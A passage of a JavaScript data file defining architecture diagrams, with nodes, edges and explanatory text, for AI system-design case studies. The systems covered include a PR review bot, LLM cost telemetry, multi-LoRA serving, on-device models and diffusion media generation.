                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Distills raw web pages into compact JSON cards containing `{claim, verbatim_quote, url, published_date}`.",
                    whyItIsHere:
                        "Passing 400k tokens of raw HTML to the Synthesizer triggers severe Context Rot; Evidence Cards compress 20× while keeping exact quotes.",
                    numbers: "Keeps Synthesizer under 35k tokens"
                },
                {
                    id: "synth",
                    icon: "brain",
                    title: "Report Synthesizer",
                    sub: "Frontier • Cites Cards Only",
                    x: 732,
                    y: 112,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Writes a cohesive executive report referencing only collected Evidence Card IDs and prioritizing newer primary official filings.",
                    whyItIsHere:
                        "Separating broad search (cheap mid-tier workers) from synthesis (Frontier model) achieves high quality under $1/report.",
                    numbers: "~35k in / 5k out (~$0.55 w/ Verifier)"
                },
                {
                    id: "verifier",
                    icon: "eval",
                    title: "Fact & Citation Verifier",
                    sub: "Cross-Checks Numbers & URLs",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Independent pass verifies every statistic, date, and URL in the draft against the verbatim quotes on the Evidence Cards.",
                    whyItIsHere:
                        "Catches contradictions (e.g., 2023 blog vs 2026 tariff filing) and hallucinated citations before delivery.",
                    numbers: "Blocks unverified claims pre-delivery"
                }
            ],
            edges: [
                { from: "user", to: "planner", step: "1", label: "Brief", kind: "sync" },
                { from: "planner", to: "budget", step: "2", label: "Alloc $1.50", kind: "sync" },
                { from: "planner", to: "workers", step: "3", label: "Fan-Out <=8", kind: "async" },
                { from: "workers", to: "scrape", step: "4", label: "Fetch URLs", kind: "sync" },
                { from: "workers", to: "cards", step: "5", label: "Distill", kind: "sync" },
                { from: "cards", to: "synth", step: "6", label: "<35k Cards", kind: "sync" },
                { from: "synth", to: "verifier", step: "7", label: "Audit", kind: "sync" },
                { from: "verifier", to: "user", step: "8", label: "Final Report", kind: "fallback" }
            ]
        },

        "case-12-pr-review-agent": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "If an AI PR bot leaves 20 picky formatting comments, developers mute it in a week! This webhook pipeline runs free deterministic static analyzers (Semgrep/linters) first, fetches full enclosing functions via AST so the LLM doesn't miss earlier null-checks, runs a second 'Skeptic Filter' pass to drop low-confidence nitpicks, and anchors every surviving comment (max 6) strictly to valid diff lines.",
            zones: [
                { label: "Webhook, AST & Free SAST", x: 12, y: 18, w: 438, h: 404 },
                { label: "Two-Stage AI Critique", x: 468, y: 18, w: 222, h: 404 },
                { label: "Line Anchoring & PR Publish", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "git",
                    icon: "code",
                    title: "GitHub / GitLab Webhook",
                    sub: "HMAC Auth • Debounce SHA",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Verifies webhook HMAC signatures, deduplicates by commit SHA, and waits 10s so rapid consecutive pushes cancel obsolete runs.",
                    whyItIsHere:
                        "Prevents a developer pushing 3 quick commits in 20 seconds from triggering 3 overlapping, duplicate bot reviews.",
                    numbers: "p95 < 45s / PR | ~$0.04 blended cost"
                },
                {
                    id: "sast",
                    icon: "shield",
                    title: "Deterministic SAST / Lint",
                    sub: "Semgrep • Typecheck ($0)",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Runs traditional rule-based security & type scanners (Semgrep, ESLint) in parallel on changed files.",
                    whyItIsHere:
                        "Never waste expensive LLM tokens pointing out missing semicolons or known SQLi patterns that deterministic tools catch for $0.",
                    numbers: "$0 token cost | Sub-5s scan"
                },
                {
                    id: "diff",
                    icon: "document",
                    title: "Diff + AST Context Fetcher",
                    sub: "Skip Lockfiles • Enclosing Fn",
                    x: 256,
                    y: 220,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Strips `package-lock.json` and generated files, ranks risky files (auth/SQL first), and grabs full enclosing functions via Tree-sitter.",
                    whyItIsHere:
                        "Reviewing raw `git diff +/-3 lines` causes false alarms like 'variable might be null' when line 12 of that function already checked it.",
                    numbers: "Groups into 2–3 logical AST hunks"
                },
                {
                    id: "hunter",
                    icon: "brain",
                    title: "LLM Bug-Hunter",
                    sub: "Races • Leaks • Logic Bugs",
                    x: 488,
                    y: 120,
                    w: 184,
                    h: 70,
                    whatItDoes:
                        "Inspects grouped diffs + enclosing AST context + `REVIEW_RULES.md` to emit structured JSON findings with severity and suggested patches.",
                    whyItIsHere:
                        "Focuses AI reasoning strictly on hard architectural bugs (race conditions, missing transactions, resource leaks) rather than syntax nits.",
                    numbers: "~10k input / 1.2k output tokens"
                },
                {
                    id: "skeptic",
                    icon: "eval",
                    title: "Skeptic Noise Filter",
                    sub: "Drop Conf <0.80 • Max 6",
                    x: 488,
                    y: 280,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Second lightweight pass challenges every candidate bug ('Is it reachable? Already guarded? Just style?') and drops low-confidence comments.",
                    whyItIsHere:
                        "Cuts noisy false positives by 65% and enforces a hard cap of 6 comments so developers actually read and action >=60% of them.",
                    numbers: "Drops ~65% noise | <20% dismissed"
                },
                {
                    id: "anchor",
                    icon: "tool",
                    title: "Diff Hunk Line Anchor",
                    sub: "Verify Line in Unified Diff",
                    x: 732,
                    y: 220,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Fuzzy-matches each finding's code snippet against valid changed hunk lines and skips any fingerprint already dismissed on an earlier push.",
                    whyItIsHere:
                        "If an LLM guesses line 84 instead of 86, GitHub's API rejects the entire batch with `422 Unprocessable Entity`.",
                    numbers: "Prevents 422 errors + repeat spam"
                },
                {
                    id: "publish",
                    icon: "gateway",
                    title: "GitHub PR Publisher",
                    sub: "Inline Diffs + Feedback Loop",
                    x: 732,
                    y: 84,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Posts crisp inline comments with 1-click Suggested Changes and records developer thumbs-up/down reactions for weekly prompt tuning.",
                    whyItIsHere:
                        "Closes the quality loop using real developer acceptance signals.",
                    numbers: ">= 60% developer actioned target"
                }
            ],
            edges: [
                { from: "git", to: "diff", step: "1", label: "Commit SHA", kind: "async" },
                { from: "diff", to: "sast", step: "2", label: "Changed Files", kind: "sync" },
                { from: "diff", to: "hunter", step: "3", label: "AST Hunks", kind: "sync" },
                { from: "sast", to: "hunter", step: "4", label: "SAST Context", kind: "sync" },
                { from: "hunter", to: "skeptic", step: "5", label: "Candidates", kind: "sync" },
                { from: "skeptic", to: "anchor", step: "6", label: "Top <=6", kind: "sync" },
                { from: "anchor", to: "publish", step: "7", label: "Post Inline", kind: "sync" }
            ]
        },

        "case-13-observability-finops": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Storing huge raw LLM prompts inside an analytics database explodes storage bills and slows dashboards down. This telemetry pipeline splits every trace span in two: tiny numbers (tokens, TTFT, micro-dollar cost) go into ClickHouse with pre-computed 1-minute rollups, while heavy Zstd-compressed prompt payloads go to cheap S3 object storage (~$160/day!) and load lazily only when an engineer clicks a trace.",
            zones: [
                { label: "Zero-Overhead SDK & Ingestion", x: 12, y: 18, w: 438, h: 404 },
                { label: "Hybrid Payload Split", x: 468, y: 18, w: 222, h: 404 },
                { label: "ClickHouse OLAP & FinOps", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "sdk",
                    icon: "code",
                    title: "Non-Blocking OTel SDK",
                    sub: "Ring Buffer (<1ms Overhead)",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Buffers up to 512 spans in a fixed 4 MB ring buffer and flushes compressed Protobuf batches asynchronously every 2 seconds.",
                    whyItIsHere:
                        "Telemetry must NEVER crash or slow down the live AI app: if the collector goes down, the ring buffer drops oldest spans cleanly.",
                    numbers: "< 1 ms app impact | 50,000 spans/sec"
                },
                {
                    id: "edge",
                    icon: "gateway",
                    title: "Collector Edge + PII Scrub",
                    sub: "Protobuf HTTP/2 • Regex",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Authenticates telemetry keys, redacts sensitive regex PII patterns at ingestion, and publishes raw spans to Kafka.",
                    whyItIsHere:
                        "Prevents raw customer secrets from entering analytics pipelines where compliance teams query cost metrics.",
                    numbers: "High-cardinality trace_id safe"
                },
                {
                    id: "kafka",
                    icon: "queue",
                    title: "Partitioned Kafka Bus",
                    sub: "Topic: ai-spans-raw",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Buffers 4.32B daily spans reliably so downstream ClickHouse and S3 consumers can scale and replay independently.",
                    whyItIsHere:
                        "Absorbs massive traffic spikes without losing billing/cost attribution records.",
                    numbers: "4.32B spans/day sustained"
                },
                {
                    id: "blob",
                    icon: "storage",
                    title: "Blob Writer -> S3 Zstd",
                    sub: "Full Prompts (~$160/day)",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Compresses full 8 KB prompt/completion JSON bodies into Zstd-packed S3 objects (~1.8 KB) and returns a `(blob_uri, byte_offset)` pointer.",
                    whyItIsHere:
                        "Keeping 7.8 TB/day of raw text inside ClickHouse slows OLAP queries and costs 10× more than S3 object blobs.",
                    numbers: "7.8 TB/d -> ~$160/day S3 storage"
                },
                {
                    id: "enrich",
                    icon: "tool",
                    title: "Pricing Enricher",
                    sub: "Effective-Dated Micro-USD",
                    x: 488,
                    y: 280,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Joins each span's `model_id` and timestamp against an effective-dated pricing catalog to stamp immutable integer `cost_micro_usd`.",
                    whyItIsHere:
                        "If a vendor cuts prices next month, historical Q1 FinOps reports must NOT retroactively rewrite past spend!",
                    numbers: "1 USD = 1,000,000 micro_usd (exact)"
                },
                {
                    id: "ch",
                    icon: "database",
                    title: "ClickHouse + T-Digest MVs",
                    sub: "180B Metadata • 1m Rollups",
                    x: 732,
                    y: 184,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Stores lightweight span metadata using `ReplacingMergeTree` (dedups Kafka replays) and computes p95/p99 latency via mergeable T-Digest Materialized Views.",
                    whyItIsHere:
                        "Pre-aggregated 1-minute rollups make 30-day multi-tenant FinOps dashboards load in ~120ms instead of scanning billions of rows.",
                    numbers: "p95 query < 400 ms | 90d hot NVMe"
                },
                {
                    id: "ui",
                    icon: "telemetry",
                    title: "Trace Explorer & FinOps",
                    sub: "Lazy-Fetch S3 Byte-Range",
                    x: 732,
                    y: 52,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Displays latency waterfalls, TTFT/TPOT trends, and Cost per Successful Task—fetching raw prompt text from S3 only when a trace is opened.",
                    whyItIsHere:
                        "Gives engineers both fast macro dashboards and 100% full-payload debugging.",
                    numbers: "Waterfall across RAG + Rerank + LLM"
                },
                {
                    id: "anomaly",
                    icon: "alert",
                    title: "Anomaly Engine & Kill-Switch",
                    sub: ">3× Burn -> Slack / Throttle",
                    x: 732,
                    y: 316,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Compares 5-minute sliding tenant spend and error rates against 7-day baselines, alerting Slack or calling the Gateway Kill-Switch API.",
                    whyItIsHere:
                        "Catches runaway agent loops or leaked keys in under 60 seconds.",
                    numbers: "< 60s anomaly detection SLA"
                }
            ],
            edges: [
                { from: "sdk", to: "edge", step: "1", label: "Async Batch", kind: "async" },
                { from: "edge", to: "kafka", step: "2", label: "Publish", kind: "async" },
                { from: "kafka", to: "blob", step: "3", label: "Raw Text", kind: "async" },
                { from: "kafka", to: "enrich", step: "4", label: "Calc Cost", kind: "async" },
                { from: "blob", to: "ch", step: "5", label: "s3_ref", kind: "async" },
                { from: "enrich", to: "ch", step: "6", label: "10k Inserts", kind: "async" },
                { from: "ch", to: "ui", step: "7", label: "120ms OLAP", kind: "sync" },
                { from: "ch", to: "anomaly", step: "8", label: "5m Burn", kind: "fallback" }
            ]
        },

        "case-14-lora-platform": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Giving 100 fine-tuned customer models their own dedicated 2× H100 GPUs would cost ~$500k/month in mostly idle hardware! Instead, Multi-LoRA keeps ONE frozen 70B base model in GPU memory and hot-swaps tiny ~160 MB weight patches across PCIe in just 3.2ms. An offline Safety Gate ensures fine-tuning never erodes safety refusals, and sticky routing keeps hot adapters pinned in VRAM.",
            zones: [
                { label: "Top: Fine-Tuning & Safety Gate (Offline)", x: 12, y: 18, w: 936, h: 170 },
                { label: "Bottom: Multi-Tenant SGMV Serving (Online)", x: 12, y: 204, w: 936, h: 218 }
            ],
            nodes: [
                {
                    id: "data",
                    icon: "document",
                    title: "Dataset Prep & Scrub",
                    sub: "MinHash Dedup • PII Strip",
                    x: 24,
                    y: 66,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Validates uploaded JSONL training rows, removes near-duplicates via MinHash, scrubs PII, and versions immutable 90/10 snapshots in S3.",
                    whyItIsHere:
                        "Duplicate rows cause models to memorize and regurgitate private data verbatim.",
                    numbers: "20k rows -> 15–45m QLoRA train"
                },
                {
                    id: "train",
                    icon: "gpu",
                    title: "Spot GPU QLoRA Trainer",
                    sub: "PyTorch / Unsloth • Rank r=16",
                    x: 266,
                    y: 66,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Trains compact Low-Rank Adaptation matrices (~120–180 MB) on preemptible A100/H100 nodes while mixing 5–10% general safety replay data.",
                    whyItIsHere:
                        "Checkpointing every 200 steps lets jobs use cheap spot GPUs safely, and safety replay prevents Catastrophic Forgetting.",
                    numbers: "~160 MB adapter vs 70 GB base"
                },
                {
                    id: "gate",
                    icon: "eval",
                    title: "Safety & Regression Gate",
                    sub: "Holdout + Red-Team >= 98%",
                    x: 510,
                    y: 66,
                    w: 186,
                    h: 68,
                    whatItDoes:
                        "Tests the trained adapter on staging GPUs for task accuracy, general reasoning retention, and adversarial safety refusal rate.",
                    whyItIsHere:
                        "Even fine-tuning on benign formatting data can accidentally undo a model's built-in safety alignment.",
                    numbers: "Blocks deploy if Red-Team < 98%"
                },
                {
                    id: "reg",
                    icon: "storage",
                    title: "Signed Adapter Registry",
                    sub: "safetensors + base_digest",
                    x: 752,
                    y: 66,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Signs passing adapters with SHA-256, `tenant_id`, and `base_model_digest`, supporting <10s instant version rollback.",
                    whyItIsHere:
                        "Prevents loading an adapter onto the wrong base model weights or unauthorized tenant account.",
                    numbers: "< 10s rollback via immutable aliases"
                },
                {
                    id: "client",
                    icon: "client",
                    title: "Tenant API Caller",
                    sub: "base-70b:tenant_sql_v4",
                    x: 24,
                    y: 288,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Sends standard chat-completion requests specifying the target fine-tuned adapter alias.",
                    whyItIsHere:
                        "Callers get custom SQL/format accuracy without managing dedicated GPU clusters.",
                    numbers: "100+ adapters on 2× H100 pool"
                },
                {
                    id: "gw",
                    icon: "gateway",
                    title: "Adapter-Affinity Router",
                    sub: "JWT Tenant Check + Sticky Hash",
                    x: 266,
                    y: 288,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Verifies the caller owns the adapter (`jwt.tenant_id === adapter.tenant_id`) and hashes `adapter_id` to warm GPU replicas.",
                    whyItIsHere:
                        "Random load balancing forces GPUs to swap 50 adapters/sec over PCIe, choking decode speed 3×.",
                    numbers: "Consistent hash w/ bounded loads"
                },
                {
                    id: "vllm",
                    icon: "lora",
                    title: "Multi-LoRA vLLM / S-LoRA",
                    sub: "SGMV Kernels • Tenant KV",
                    x: 510,
                    y: 288,
                    w: 186,
                    h: 68,
                    whatItDoes:
                        "Processes mixed batches (Base + Adapter A + Adapter B together) using SGMV GPU kernels while isolating KV-cache keys by `(tenant, adapter_ver)`.",
                    whyItIsHere:
                        "Delivers <5% decode overhead and guarantees Tenant A's KV prefix activations never leak into Tenant B's reply.",
                    numbers: "~70 GB free HBM for KV cache"
                },
                {
                    id: "ram",
                    icon: "cache",
                    title: "3-Tier Adapter Cache",
                    sub: "HBM (16) <- RAM (200) <- S3",
                    x: 752,
                    y: 288,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Pins 16 hottest adapters in 2.56 GB GPU HBM, caches 200 warm adapters in Host DDR5 RAM (3.2ms PCIe swap!), and pulls cold ones from S3.",
                    whyItIsHere:
                        "Packs 100+ enterprise models onto 4–8 shared GPUs (~$15k/mo) instead of 200 dedicated idle GPUs (~$500k/mo).",
                    numbers: "3.2 ms Host RAM -> GPU swap (PCIe 5)"
                }
            ],
            edges: [
                { from: "data", to: "train", step: "1", label: "JSONL", kind: "async" },
                { from: "train", to: "gate", step: "2", label: "Eval", kind: "async" },
                { from: "gate", to: "reg", step: "3", label: "Publish", kind: "async" },
                { from: "client", to: "gw", step: "4", label: "API Call", kind: "sync" },
                { from: "gw", to: "vllm", step: "5", label: "Sticky Route", kind: "sync" },
                { from: "reg", to: "ram", step: "6", label: "Cold Pull", kind: "async" },
                { from: "ram", to: "vllm", step: "7", label: "3.2ms Swap", kind: "sync" }
            ]
        },

        "case-15-edge-ai": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Running a compact 3B–8B quantized model locally on a phone or laptop costs \$0 in cloud bills and works in airplane mode—but phones kill apps that exceed ~2.5 GB RAM or overheat! This hybrid system keeps weights memory-mapped (`mmap`), handles 75% of private queries locally with embedded SQLite-vec, escalates heavy or thermally hot tasks to Cloud APIs, and syncs encrypted history via CRDTs.",
            zones: [
                { label: "On-Device Edge Execution (Private & Offline-First)", x: 12, y: 18, w: 604, h: 404 },
                { label: "Hybrid Cloud Escalation & E2EE Sync", x: 634, y: 18, w: 314, h: 404 }
            ],
            nodes: [
                {
                    id: "telemetry",
                    icon: "alert",
                    title: "Thermal & Battery Guard",
                    sub: "RAM • Battery <15% • >42°C",
                    x: 24,
                    y: 52,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Subscribes to OS thermal pressure (`ProcessInfo.thermalState`), free RAM, and battery level before allowing heavy local inference.",
                    whyItIsHere:
                        "Sustained local GPU work throttles phone CPUs by 60% and triggers iOS/Android jetsam OOM app kills.",
                    numbers: "Auto-offload if >42°C or battery <15%"
                },
                {
                    id: "device",
                    icon: "mobile",
                    title: "Local-First App Router",
                    sub: "<5ms Edge Decision Gate",
                    x: 24,
                    y: 210,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Checks offline status, privacy-vault flags, thermal health, and prompt size (<4k tokens) to pick Local SLM vs. Cloud.",
                    whyItIsHere:
                        "Handles 65–80% of daily drafts, replies, and private note lookups locally at $0 API cost.",
                    numbers: "Saves ~$180k–$400k/mo per 1M devices"
                },
                {
                    id: "local_rag",
                    icon: "vector",
                    title: "Embedded SQLite-Vec",
                    sub: "Private On-Device Notes",
                    x: 264,
                    y: 52,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Indexes personal notes, emails, and files directly inside an embedded vector store on the user's device.",
                    whyItIsHere:
                        "Grounds tiny 3B models in real personal facts so they don't hallucinate, with zero private data uploaded to servers.",
                    numbers: "100% offline private retrieval"
                },
                {
                    id: "slm",
                    icon: "gpu",
                    title: "Local SLM (mmap Q4_K_M)",
                    sub: "3B–8B on NPU / Metal / Vulkan",
                    x: 264,
                    y: 210,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Runs 4-bit quantized weights via memory-mapped I/O (`mmap`) under a strict single-inference mutex and 3-minute idle eviction.",
                    whyItIsHere:
                        "`mmap` boots instantly via OS page cache without double-copying RAM; idle eviction prevents OS background kills.",
                    numbers: "2.4 GB total RAM | ~30 tok/s | <150ms TTFT"
                },
                {
                    id: "storage",
                    icon: "storage",
                    title: "Wi-Fi Model Updater",
                    sub: "HTTP Range + Ed25519 Verify",
                    x: 264,
                    y: 340,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Downloads 2–5 GB quantized GGUF/CoreML bundles over Wi-Fi into `.tmp` with resumable Range requests and verifies SHA-256 + Ed25519.",
                    whyItIsHere:
                        "A single corrupted byte inside a 4 GB weight file crashes the native inference engine on first prompt.",
                    numbers: "Atomic swap after checksum pass"
                },
                {
                    id: "cloud_gw",
                    icon: "cloud",
                    title: "Cloud LLM Escalation",
                    sub: "25% Heavy / Web / Hot Calls",
                    x: 668,
                    y: 120,
                    w: 244,
                    h: 70,
                    whatItDoes:
                        "Receives complex multi-hop or >8k-token queries (with unnecessary private context stripped) and displays a clear 'Cloud Assisted' badge.",
                    whyItIsHere:
                        "Lets users access frontier reasoning or live web search seamlessly whenever a 3B phone model isn't enough.",
                    numbers: "~25% escalated | Explicit privacy badge"
                },
                {
                    id: "sync",
                    icon: "queue",
                    title: "E2EE CRDT Sync Service",
                    sub: "Lamport Clock Delta Log",
                    x: 668,
                    y: 280,
                    w: 244,
                    h: 68,
                    whatItDoes:
                        "Encrypts conversation turns end-to-end on device and syncs offline edits conflict-free across laptop and phone once online.",
                    whyItIsHere:
                        "Offline edits on a plane merge cleanly with desktop chats later without overwriting history.",
                    numbers: "End-to-end encrypted append-only log"
                }
            ],
            edges: [
                { from: "device", to: "telemetry", step: "1", label: "Check Temp", kind: "sync" },
                { from: "device", to: "local_rag", step: "2", label: "Local Notes", kind: "sync" },
                { from: "local_rag", to: "slm", step: "3", label: "75% Local", kind: "sync" },
                { from: "storage", to: "slm", step: "4", label: "mmap Weights", kind: "async" },
                { from: "device", to: "cloud_gw", step: "5", label: "25% Escalate", kind: "fallback" },
                { from: "device", to: "sync", step: "6", label: "E2EE Deltas", kind: "async" },
                { from: "cloud_gw", to: "sync", step: "7", label: "Sync History", kind: "async" }
            ]
        },

        "case-16-diffusion-media": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Generating an image or video takes 20–30 sequential GPU denoising steps (4–45 seconds)—way too slow for a blocking HTTP request! So the API Edge checks prompt safety first, routes jobs via Consistent Hashing to GPUs that already hold that 12 GB base model warm in VRAM, streams step progress over Redis/SSE, and runs a pixel NSFW scan + C2PA watermark *before* uploading to the CDN.",
            zones: [
                { label: "Prompt Safety & Affinity Queue", x: 12, y: 18, w: 438, h: 404 },
                { label: "Warm Diffusion GPU Pool", x: 468, y: 18, w: 222, h: 404 },
                { label: "Pixel Guard, C2PA & CDN", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "client",
                    icon: "client",
                    title: "Creator UI / App",
                    sub: "POST /generate + SSE",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Submits prompt, model, LoRA style, and seed, then displays live denoising percentage and preview frames via SSE.",
                    whyItIsHere:
                        "Allows instant Cancel if the user clicks Regenerate, saving GPU seconds.",
                    numbers: "Image p95 < 7s | Video 18–45s"
                },
                {
                    id: "guard_in",
                    icon: "shield",
                    title: "Prompt Safety & Enhancer",
                    sub: "Text Classifier (<20ms)",
                    x: 256,
                    y: 84,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Blocks disallowed prompts before wasting expensive GPU time and checks compute-credit quotas.",
                    whyItIsHere:
                        "Rejecting bad prompts in 20ms on CPU saves 4+ seconds of H100 compute.",
                    numbers: "< 20 ms pre-queue safety gate"
                },
                {
                    id: "queue",
                    icon: "queue",
                    title: "Model-Affinity Queue",
                    sub: "Consistent Hash (P0 vs P2)",
                    x: 256,
                    y: 264,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Separates interactive P0 renders from P2 batch jobs and routes by `model_family` to warm GPU pools.",
                    whyItIsHere:
                        "Swapping a 12 GB model from disk adds 10+ seconds; sticky queues keep weights warm in HBM.",
                    numbers: "14 peak renders/s (~57 active slots)"
                },
                {
                    id: "wcache",
                    icon: "cache",
                    title: "Warm HBM / RAM Weights",
                    sub: "DiT + T5 + ControlNet",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Keeps the 12 GB base DiT, 5 GB T5 text encoder, and popular 250 MB style LoRAs pinned in GPU HBM / DDR5 RAM.",
                    whyItIsHere:
                        "Avoids 8–20s cold disk loads on every request.",
                    numbers: "~24.5 GB pinned on 80 GB H100"
                },
                {
                    id: "dit",
                    icon: "gpu",
                    title: "DiT Denoising + VAE",
                    sub: "24 Steps (~150ms/step)",
                    x: 488,
                    y: 196,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Runs 20–28 sequential denoising steps (polling Redis cancel flag each step) and decodes latent tensors via VAE.",
                    whyItIsHere:
                        "Core GPU compute stage; optional 4-step distilled preview returns drafts in <1s.",
                    numbers: "~4.05s total / 1024×1024 image"
                },
                {
                    id: "stream",
                    icon: "telemetry",
                    title: "Redis Progress Stream",
                    sub: "Step % + Cancel Flag",
                    x: 488,
                    y: 328,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Relays step percentages (`25% -> 50%`) to the client SSE stream and signals immediate abort on cancel.",
                    whyItIsHere:
                        "Polls cancel flag between every step so aborted jobs stop within 150ms.",
                    numbers: "< 200 ms abort responsiveness"
                },
                {
                    id: "nsfw",
                    icon: "eval",
                    title: "Post-Gen Pixel Gate",
                    sub: "CLIP-NSFW Pre-Upload",
                    x: 732,
                    y: 112,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Scans decoded pixels for policy violations *before* any file touches object storage or CDN.",
                    whyItIsHere:
                        "Catches prompt euphemisms that bypassed text moderation before unsafe pixels become public URLs.",
                    numbers: "100% pixels scanned pre-CDN"
                },
                {
                    id: "c2pa",
                    icon: "storage",
                    title: "C2PA Signer & S3 CDN",
                    sub: "Provenance + Signed URL",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Embeds cryptographic C2PA AI-provenance manifest + watermark, saves to S3, and emits signed CDN URL.",
                    whyItIsHere:
                        "Proves media authenticity and prevents hotlinking of private tenant assets.",
                    numbers: "~240 GB/day S3 media output"
                }
            ],
            edges: [
                { from: "client", to: "guard_in", step: "1", label: "Prompt", kind: "sync" },
                { from: "guard_in", to: "queue", step: "2", label: "Safe Job", kind: "sync" },
                { from: "queue", to: "dit", step: "3", label: "Sticky Model", kind: "async" },
                { from: "wcache", to: "dit", step: "4", label: "Warm HBM", kind: "sync" },
                { from: "dit", to: "stream", step: "5", label: "Step %", kind: "async" },
                { from: "dit", to: "nsfw", step: "6", label: "Pixels", kind: "sync" },
                { from: "nsfw", to: "c2pa", step: "7", label: "Clean Asset", kind: "sync" },
                { from: "c2pa", to: "client", step: "8", label: "Signed URL", kind: "fallback" }
            ]
        },

        "case-17-global-realtime-copilot": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "At 50,000 global requests per second, one region or one shared queue isn't safe. Global Anycast routes EU/US/APAC users to compliant home regions; Bulkheads + AIMD Concurrency isolate noisy tenants; Apache Flink embeds live events into Hot HNSW in <800ms (with a DLQ for poison pills); bounded Hedging cuts p99 lag; and Sagas undo failed multi-step agent actions cleanly.",
            zones: [
                { label: "Geo-Edge, Bulkheads & Zero-Trust", x: 12, y: 18, w: 438, h: 404 },
                { label: "Sub-Second Stream RAG & Saga", x: 468, y: 18, w: 222, h: 404 },
                { label: "KEDA GPU Fleet & Failover", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "geo",
                    icon: "globe",
                    title: "Anycast + Geo-DNS Edge",
                    sub: "US / EU GDPR / APAC Cells",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Routes users to nearest healthy region while pinning GDPR/sovereign tenants strictly inside compliant home regions.",
                    whyItIsHere:
                        "Delivers 99.99% global availability and prevents illegal cross-border data transfers.",
                    numbers: "50k Peak RPS | <15s failover"
                },
                {
                    id: "bulkhead",
                    icon: "shield",
                    title: "Bulkheads + AIMD + mTLS",
                    sub: "Dedicated vs Shared Pools",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Enforces SPIFFE mTLS, BYOK KMS keys, separate tenant-tier thread pools (Bulkheads), and AIMD live concurrency caps.",
                    whyItIsHere:
                        "Stops one noisy customer or slow tool from exhausting shared gateway sockets or GPUs.",
                    numbers: "p99 TTFT < 650 ms | Instant BYOK shred"
                },
                {
                    id: "flink",
                    icon: "queue",
                    title: "Kafka + Flink Stream RAG",
                    sub: "Window Embed (<800ms Lag)",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Processes live alerts/feeds in Flink, micro-batches embeddings on MIG GPU slices, and upserts to Hot HNSW.",
                    whyItIsHere:
                        "3-minute batch CDC is too slow for real-time SOC triage or live call-center copilots.",
                    numbers: "12k events/sec | <800ms freshness"
                },
                {
                    id: "dlq",
                    icon: "alert",
                    title: "Poison-Pill DLQ Quarantine",
                    sub: "Max 3 Retries -> Isolate",
                    x: 256,
                    y: 316,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Quarantines corrupted 500 MB events or malformed spans into `dlq_quarantine` after 3 jittered retries.",
                    whyItIsHere:
                        "Prevents one malformed event from crashing Flink/Kafka consumers in an infinite rebalance loop.",
                    numbers: "0 stalled Kafka partitions"
                },
                {
                    id: "hotvec",
                    icon: "vector",
                    title: "Hot HNSW + Cold DiskANN",
                    sub: "Bounded Hedged Reads (<=5%)",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Fans queries across 24h in-memory Hot HNSW + 200M Cold DiskANN, firing a hedged backup read if p95 > 90ms.",
                    whyItIsHere:
                        "Cuts p99 retrieval tail lag ~40% for +0.75% compute while auto-disabling if KV > 75%.",
                    numbers: "<30ms Hot+Cold fan-out"
                },
                {
                    id: "saga",
                    icon: "orchestrator",
                    title: "Durable Saga Coordinator",
                    sub: "Compensating Undo Steps",
                    x: 488,
                    y: 196,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Runs multi-service forward tools with Idempotency Keys and executes reverse undo actions if Step N fails.",
